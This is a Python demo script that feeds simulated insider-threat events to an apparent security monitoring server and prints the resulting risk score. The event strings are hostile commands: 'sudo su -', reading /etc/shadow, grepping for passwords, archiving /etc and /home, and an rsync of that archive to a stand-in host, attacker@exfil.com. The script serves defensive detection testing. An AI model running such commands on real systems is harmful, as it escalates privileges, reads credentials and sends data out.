"""
Demo 3: Malicious insider.
- Privilege escalation (sudo, su)
- Access to /etc/shadow, credential-like paths
- Large upload (data exfil)
- Lateral movement–style commands (scp, rsync to external)
- Expected: critical risk, autonomous response (session kill, alert, etc.).
"""

import asyncio
import os
import sys

sys.path.insert(0, os.path.dirname(os.path.dirname(os.path.abspath(__file__))))

from client_agent.agent import send_batch, make_event, DEFAULT_USER, DEFAULT_HOST


async def main():
    base = os.getenv("SOC_SERVER", "http://localhost:8000")
    events = [
        make_event("sudo su -", privilege_escalation=True, root_access=True, hour=1),
        make_event("cat /etc/shadow", file_path="/etc/shadow", hour=1),
        make_event("grep -r password /var/www/", hour=2),
        make_event("tar czf /tmp/backup.tar.gz /etc /home", hour=2),
        make_event("rsync -avz /tmp/backup.tar.gz attacker@exfil.com:/data/", bytes_uploaded=80_000_000, hour=3),
    ]
    out = await send_batch(base, events, DEFAULT_USER, DEFAULT_HOST)
    print("Risk score:", out.get("risk_score"))
    print("Severity:", out.get("severity"))
    print("Is threat:", out.get("is_threat"))
    print("Reasons:", out.get("reasons", [])[:5])
    print("Check /api/v1/alerts and /api/v1/response/actions (with JWT) for autonomous actions.")


if __name__ == "__main__":
    asyncio.run(main())
